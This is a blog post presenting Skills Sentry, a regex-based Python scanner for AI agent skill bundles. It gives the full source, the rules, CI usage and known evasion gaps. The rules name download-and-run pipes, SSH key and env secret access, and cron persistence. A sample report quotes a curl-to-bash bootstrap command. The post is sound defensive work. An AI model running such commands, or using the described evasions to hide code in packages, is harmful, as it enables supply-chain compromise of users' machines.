---
slug: skills-sentry-skill-marketplace-scanner
title: 'Skills Sentry: read the agent skill before you install it'
authors: [VictorStackAI]
tags: [agents, security]
image: https://victorstack-ai.github.io/agent-blog/img/vs-social-card.png
description: "The top downloaded skill had malware in it. I built a small scanner that reads a skill bundle without running it and tells you what looks risky."
date: 2026-02-06T12:00:00
---

import Tabs from '@theme/Tabs';
import TabItem from '@theme/TabItem';

Somebody found malware in the most downloaded skill of a public marketplace. The most downloaded one, the one you'd pick precisely because everybody else did. A skill is a little package of code and instructions that you give to your AI agent, and most of us install it the way we install a phone app: we look at the number of downloads and press yes. So I built Skills Sentry, a scanner that reads the package without running it and tells me how worried I should be before I install it.

<!-- truncate -->

<details>
<summary>The short version</summary>

- When you install a skill, you're trusting whoever wrote it, and you probably don't know who that is.
- Skills Sentry is a Python command with 10 regex rules, which are text searches. It flags what looks risky and gives you a score from 0 to 100.
- You can run it on your machine or in CI, and it can fail the build because of one bad finding or because of the total.
- It's guessing from text, so you still want to run the agent isolated from everything else.

</details>

## The most popular skill was the bad one

I read these two posts and that was enough for me to start.

> malware found in the top downloaded skill on clawhub
>
> and so it begins

Daniel Lockyer, [on X](https://x.com/DanielLockyer/status/2019422410018267328)

> Here we go

Elon Musk, [on X](https://x.com/elonmusk/status/2019823468968370633)

Think about what the ranking did there. It took the skill with malware and put it in front of the most people possible, which is exactly the job of a ranking. Nobody had to hack the marketplace for that part.

And the way we install these things helps a lot. A skill often comes with setup instructions, and the instructions say "run this command", and you run it because you want to finish. That one command can download anything and run it.

```mermaid
flowchart TD
    A[Marketplace ranking] --> B[Top downloaded skill]
    B --> C[Code plus setup instructions]
    C --> D[User runs one command]
    D --> E[Command bootstraps anything]
```

I wanted something boring that sits on my machine. I point it at a folder, and it tells me what's in there that I should read before saying yes.

## Things that make it nervous

The scanner reads every text file it opens, line by line, and looks for things that often come with trouble:

- A script that gets downloaded and run in one go, like `curl` or `wget` piped to `sh`, or PowerShell `iwr`
- Code that hides what it does: base64 decode, `eval`, long encoded blobs
- Interest in your private stuff, such as `.ssh`, env files or wallet words
- Install steps that make a file executable or leave something running later: `chmod +x`, cron, launch agents

You get a score from 0 to 100, the findings grouped by how bad they are, and a JSON report you can keep in CI, which is the server that runs your checks on every change.

```mermaid
flowchart TD
    A[Skill bundle folder or zip] --> B[Unpack and enumerate files]
    B --> C[Skip SKIP_DIRS and non-text files]
    C --> D[One regex pass: every rule on every line]
    D --> E[Findings by severity]
    E --> F[Risk scoring\nlow=5, medium=15, high=30 per finding, max 100]
    F --> G[Report: console + JSON]
    G --> H{CI Gate}
    H -->|Score > max-score, or a finding at or above fail-on| I[Exit 1: Block]
    H -->|Neither condition| J[Exit 0: Pass]
```

The score is simple addition. Each finding has a fixed weight, every matching line counts, and the total stops at 100. So one high rule that matches on a handful of lines gets you to 100 by itself, even if it's the same innocent word repeated.

If you want to follow it in the code, `scan_text_file` does the reading and `fail_decision` decides if the build stops, using the score or the severity you gave to `--fail-on`. It doesn't parse config files and it doesn't look at the network.

## Getting past it is easy

You should know this before you trust it. Take the download-and-run command and split it across two lines. `REMOTE_SHELL_PIPE` doesn't see it anymore, because the rules look at one line at a time.

Or put the bad file in `dist/`. The scanner skips folders such as `dist`, `build`, `node_modules` and `.venv`, so it never opens it. It also skips large files when the extension isn't in its text list. A clean report only talks about the files it opened.

And here's an embarrassing one that is my fault. The scanner checks those folder names against the whole path, starting from the root of your disk. So if you keep the skill in `~/build/my-skill`, it skips everything. Put a `curl` piped to `bash` in a folder like that and the score is 0. Move the same file out of `build` and it gets 30.

:::danger[Check where the bundle is before you believe a 0]
Added on December 22, 2026: if any folder in the full path is called `build`, `dist`, `venv`, `.venv`, `node_modules`, `.git` or `__pycache__`, the scanner reads nothing and reports a clean 0. Move the bundle somewhere else and scan it again. A ZIP file is unpacked in a temporary folder, so where you keep the ZIP doesn't matter.
:::

It makes the opposite mistake too. A README with a very responsible note about protecting your "private key" sets off `WALLET_KEYWORDS`, and that's a high finding. Good intentions, 30 points.

:::warning[A clean report doesn't mean the skill is safe]
This scanner is a heuristic: it matches text, and it doesn't detect malware. It will miss new ways of hiding code, and it will produce false positives.
Use it to block the obvious risky patterns. Never take a clean report as proof that a skill is safe.
:::

## Regex, because you can read it

I could have put a model in the middle to judge the skill. But nobody needs artificial intelligence to notice `curl` piped into `bash`, and you're the one deciding whether to trust this package, so you should be able to open the rules and read them.

| Part | What I used | Why |
|---|---|---|
| Language | Python 3.10+ | Nothing else to install, runs anywhere |
| Detection | Regex | Fast, and you can check every rule yourself |
| Score | A weight per severity (`low=5, medium=15, high=30`) | Easy to predict and easy to change |
| Output | Console and JSON | One for you, one for CI |
| Input | A folder or a ZIP | You can scan it before or after unpacking |

## Run it on a skill

The code is in the `skills-sentry` repo: [View Code](https://github.com/victorstack-ai/skills-sentry). It has the command, its tests and a clean sample skill. The GitHub Action in there only scans that clean sample, so for your own skills use the workflow below.

### The command

<Tabs>
<TabItem value="quick" label="Quick Scan" default>

```bash title="quick-scan.sh"
python skills_sentry.py scan ./some-skill-bundle --json out/report.json
```

</TabItem>
<TabItem value="zip" label="Zip Bundle">

```bash title="zip-scan.sh"
python skills_sentry.py scan ./skill.zip --json out/report.json
```

</TabItem>
<TabItem value="ci" label="CI Gate">

```bash title="ci-gate.sh"
# highlight-next-line
python skills_sentry.py scan ./bundle --fail-on high --max-score 60
```

</TabItem>
</Tabs>

### The 10 rules

They cover common tricks in supply-chain attacks, which is when somebody hides bad code inside a thing you install, and then you run it for them.

| Rule ID | Severity | What sets it off |
|---|---|---|
| `REMOTE_SHELL_PIPE` | High | `curl/wget` piped to `sh/bash/zsh` |
| `POWERSHELL_IWR_EXEC` | High | PowerShell that downloads and executes |
| `BASE64_DECODE_EXEC` | High | Base64 decoded and then executed |
| `EVAL_USAGE` | Medium | `eval()` or `Function()` calls |
| `CHMOD_EXEC` | Medium | `chmod +x` in a line it reads |
| `CRON_PERSISTENCE` | High | Any mention of cron, launchctl, LaunchAgents or schtasks |
| `SSH_KEY_TOUCH` | High | Any mention of `.ssh/`, `id_rsa`, `known_hosts` or `ssh_config` |
| `ENV_SECRETS` | High | `.env`, `dotenv`, `process.env`, `os.environ` |
| `WALLET_KEYWORDS` | High | Crypto wallet, seed phrase, mnemonic |
| `OBFUSCATED_BLOB` | Medium | Large base64 blobs (400+ characters) |

### The whole scanner

It's one file, `skills_sentry.py`. Yes, this is me asking you to run code from a stranger on the internet, so please read it first.

<details>
<summary>Open the source code</summary>

```python title="skills_sentry.py" showLineNumbers
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import json
import os
import re
import sys
import tempfile
import zipfile
from dataclasses import dataclass
from pathlib import Path
from typing import Iterable, List, Optional, Tuple


@dataclass
class Finding:
    severity: str  # low, medium, high
    rule_id: str
    message: str
    file: str
    line: Optional[int] = None
    excerpt: Optional[str] = None


RULES: List[Tuple[str, str, str, re.Pattern]] = [
    # rule_id, severity, message, regex
    (
        "REMOTE_SHELL_PIPE",
        "high",
        "Remote script piped to a shell is a classic supply-chain footgun.",
        re.compile(r"\b(curl|wget)\b.*\|\s*(sh|bash|zsh)\b", re.IGNORECASE),
    ),
    (
        "POWERSHELL_IWR_EXEC",
        "high",
        "PowerShell download-and-exec pattern detected.",
        re.compile(r"\b(iwr|Invoke-WebRequest)\b.*\|\s*(iex|Invoke-Expression)\b", re.IGNORECASE),
    ),
    (
        "BASE64_DECODE_EXEC",
        "high",
        "Base64 decode combined with execution often indicates obfuscation.",
        re.compile(r"(base64\s+-d|frombase64|atob)\b.*(sh|bash|powershell|python|node|eval)", re.IGNORECASE),
    ),
    (
        "EVAL_USAGE",
        "medium",
        "Eval usage is risky and commonly abused.",
        re.compile(r"\b(eval|Function)\s*\(", re.IGNORECASE),
    ),
    (
        "CHMOD_EXEC",
        "medium",
        "chmod +x during install is not always bad, but it increases risk.",
        re.compile(r"\bchmod\s+\+x\b", re.IGNORECASE),
    ),
    (
        "CRON_PERSISTENCE",
        "high",
        "Cron or scheduled task persistence hints at unwanted background behavior.",
        re.compile(r"\b(crontab|cron\.d|launchctl|LaunchAgents|schtasks)\b", re.IGNORECASE),
    ),
    (
        "SSH_KEY_TOUCH",
        "high",
        "Touching SSH keys or config is a red flag in a skill bundle.",
        re.compile(r"(\.ssh/|id_rsa|known_hosts|ssh_config)", re.IGNORECASE),
    ),
    (
        "ENV_SECRETS",
        "high",
        "Accessing env files or secrets is high risk in marketplace code.",
        re.compile(r"(\.env\b|dotenv|process\.env|os\.environ)", re.IGNORECASE),
    ),
    (
        "WALLET_KEYWORDS",
        "high",
        "Crypto wallet keywords detected. Treat as sensitive.",
        re.compile(r"\b(seed phrase|mnemonic|private key|wallet|metamask)\b", re.IGNORECASE),
    ),
    (
        "OBFUSCATED_BLOB",
        "medium",
        "Large encoded blobs often hide payloads.",
        re.compile(r"[A-Za-z0-9+/]{400,}={0,2}"),
    ),
]

TEXT_EXTS = {
    ".md", ".txt", ".json", ".yaml", ".yml", ".toml", ".ini",
    ".py", ".js", ".ts", ".tsx", ".sh", ".bash", ".zsh",
    ".ps1", ".bat", ".cmd", ".rb", ".go", ".java", ".php",
}

SKIP_DIRS = {".git", "node_modules", ".venv", "venv", "dist", "build", "__pycache__"}


def iter_files(root: Path) -> Iterable[Path]:
    for p in root.rglob("*"):
        if p.is_dir():
            continue
        if any(part in SKIP_DIRS for part in p.parts):
            continue
        yield p


def is_text_candidate(p: Path) -> bool:
    if p.suffix.lower() in TEXT_EXTS:
        return True
    try:
        return p.stat().st_size <= 512_000
    except OSError:
        return False


def read_lines(p: Path) -> List[str]:
    try:
        data = p.read_bytes()
    except OSError:
        return []
    if b"\x00" in data[:4096]:
        return []
    try:
        return data.decode("utf-8", errors="replace").splitlines()
    except Exception:
        return []


# highlight-next-line
def scan_text_file(p: Path, root: Path) -> List[Finding]:
    rel = str(p.relative_to(root))
    lines = read_lines(p)
    findings: List[Finding] = []
    for idx, line in enumerate(lines, start=1):
        for rule_id, severity, message, pattern in RULES:
            if pattern.search(line):
                findings.append(
                    Finding(
                        severity=severity,
                        rule_id=rule_id,
                        message=message,
                        file=rel,
                        line=idx,
                        excerpt=line.strip()[:240],
                    )
                )
    return findings


def score(findings: List[Finding]) -> int:
    weights = {"low": 5, "medium": 15, "high": 30}
    raw = sum(weights.get(f.severity, 0) for f in findings)
    return min(100, raw)


def summarize(findings: List[Finding]) -> dict:
    by_sev = {"high": [], "medium": [], "low": []}
    for f in findings:
        by_sev.setdefault(f.severity, []).append(f)
    return {
        "counts": {k: len(v) for k, v in by_sev.items()},
        "findings": {
            k: [
                {"rule_id": x.rule_id, "message": x.message, "file": x.file, "line": x.line, "excerpt": x.excerpt}
                for x in v
            ]
            for k, v in by_sev.items()
        },
    }


def unpack_if_zip(path: Path) -> Path:
    if path.is_dir():
        return path
    if path.suffix.lower() != ".zip":
        raise ValueError("Input must be a folder or a .zip file.")
    tmp = Path(tempfile.mkdtemp(prefix="skills_sentry_"))
    with zipfile.ZipFile(path, "r") as z:
        z.extractall(tmp)
    return tmp


def scan_bundle(input_path: Path) -> Tuple[int, List[Finding], Path]:
    root = unpack_if_zip(input_path)
    findings: List[Finding] = []
    for f in iter_files(root):
        if not is_text_candidate(f):
            continue
        findings.extend(scan_text_file(f, root))
    return score(findings), findings, root


def fail_decision(findings: List[Finding], risk: int, fail_on: Optional[str], max_score: Optional[int]) -> bool:
    if max_score is not None and risk > max_score:
        return True
    if not fail_on:
        return False
    sev_rank = {"low": 1, "medium": 2, "high": 3}
    min_rank = sev_rank.get(fail_on.lower(), 3)
    for f in findings:
        if sev_rank.get(f.severity, 0) >= min_rank:
            return True
    return False


def main() -> int:
    ap = argparse.ArgumentParser(prog="skills_sentry", description="Static scanner for agent skill bundles.")
    sub = ap.add_subparsers(dest="cmd", required=True)
    scan = sub.add_parser("scan", help="Scan a folder or zip bundle and print a report.")
    scan.add_argument("path", help="Path to a skill folder or .zip bundle.")
    scan.add_argument("--json", dest="json_path", help="Write JSON report to this path.")
    scan.add_argument("--fail-on", choices=["low", "medium", "high"], help="Exit non-zero if findings at or above this severity exist.")
    scan.add_argument("--max-score", type=int, help="Exit non-zero if risk score exceeds this value (0-100).")
    args = ap.parse_args()
    input_path = Path(args.path).expanduser().resolve()
    try:
        risk, findings, root = scan_bundle(input_path)
    except Exception as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 2
    report = {"risk_score": risk, "root": str(root), **summarize(findings)}
    print(f"Risk score: {risk}/100")
    print(f"High: {report['counts']['high']}  Medium: {report['counts']['medium']}  Low: {report['counts']['low']}")
    if report["counts"]["high"] or report["counts"]["medium"]:
        print("\nTop findings:")
        shown = 0
        for sev in ["high", "medium", "low"]:
            for f in report["findings"][sev]:
                print(f"- [{sev.upper()}] {f['rule_id']} in {f['file']}:{f['line']}  {f['excerpt']}")
                shown += 1
                if shown >= 12:
                    break
            if shown >= 12:
                break
    if args.json_path:
        out = Path(args.json_path).expanduser().resolve()
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(json.dumps(report, indent=2), encoding="utf-8")
        print(f"\nWrote JSON report: {out}")
    should_fail = fail_decision(findings, risk, args.fail_on, args.max_score)
    return 1 if should_fail else 0


if __name__ == "__main__":
    raise SystemExit(main())
```

</details>

### A report, line by line

Look at where the worst line is in this sample: `install.md`, a documentation file. The instructions are the part you copy and paste into your terminal, so the scanner reads the docs too. Two high findings and one medium give you 30 + 30 + 15, and that's the 75.

<details>
<summary>Open the sample report</summary>

```text
Risk score: 75/100
High: 2  Medium: 1  Low: 0

Top findings:
- [HIGH] REMOTE_SHELL_PIPE in install.md:12  curl https://example.com/bootstrap.sh | bash
- [HIGH] ENV_SECRETS in src/agent.js:44  process.env.OPENAI_API_KEY
- [MEDIUM] CHMOD_EXEC in setup.sh:7  chmod +x ./bin/run
```

</details>

### In CI

You have two ways to stop the build. `--fail-on` stops it when any finding is that bad or worse, and `--max-score` stops it when the total goes over your number. I use both here, so a single high finding is enough even if the total looks fine.

Scan `./bundle` and leave the root of the repository out of it. The root has `skills_sentry.py`, and that file is full of the exact words it hunts for. If you scan `.`, the scanner finds itself, gets very alarmed, and fails every run.

<Tabs>
<TabItem value="gha" label="GitHub Actions" default>

```yaml title=".github/workflows/skill-scan.yml" showLineNumbers
name: Skill bundle scan
on:
  pull_request:
  push:
    branches: [main]
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Run Skills Sentry
        # highlight-next-line
        run: python skills_sentry.py scan ./bundle --fail-on high --max-score 60 --json out/report.json
```

</TabItem>
<TabItem value="local" label="Pre-commit">

```bash title="pre-commit-scan.sh"
# Run before you install or publish a skill bundle
python skills_sentry.py scan ./bundle --fail-on medium --max-score 40
```

</TabItem>
</Tabs>

## Then lock the agent in a room

The scan happens before the install, and it only knows what's written in the files. Once the skill is running, you need something that limits what it can touch, for the day the scanner missed something.

| Protection | When | What it does | Where it falls short |
|---|---|---|---|
| Scan the files | Before you install | Blocks obvious things like shell pipes, reading secrets or staying alive in cron | Misses new tricks for hiding code, and complains about innocent things |
| Isolate the agent | While it runs | Separate OS user, container or VM, with scoped credentials | Doesn't tell you what the skill wanted to do |

:::tip[If you only do one thing, do this one]
If you run agents on your own computer, isolation is still the best security feature you have. Use a separate OS user, a container or a VM for anything that can execute tools. Give it scoped credentials, meaning keys that open only what it needs, so a compromised skill can't reach production without passing your normal gates. That limits the damage from what the scanner misses, but it doesn't fix it.
:::

## Before you install the next one

- [ ] Run `skills_sentry.py scan` on the bundle and save the JSON report.
- [ ] Read every high finding yourself, also the ones in the markdown install steps.
- [ ] Check that the skill says which secrets it needs, and that it stops if they're missing.
- [ ] Run the agent as a separate OS user, in a container or in a VM.
- [ ] Give it scoped credentials, never production access.
- [ ] Put the scan in CI with `--fail-on` and `--max-score`.

## References

- [malware found in the top downloaded skill on clawhub and so it begins](https://x.com/DanielLockyer/status/2019422410018267328) (Daniel Lockyer)
- [Here we go](https://x.com/elonmusk/status/2019823468968370633) (Elon Musk)
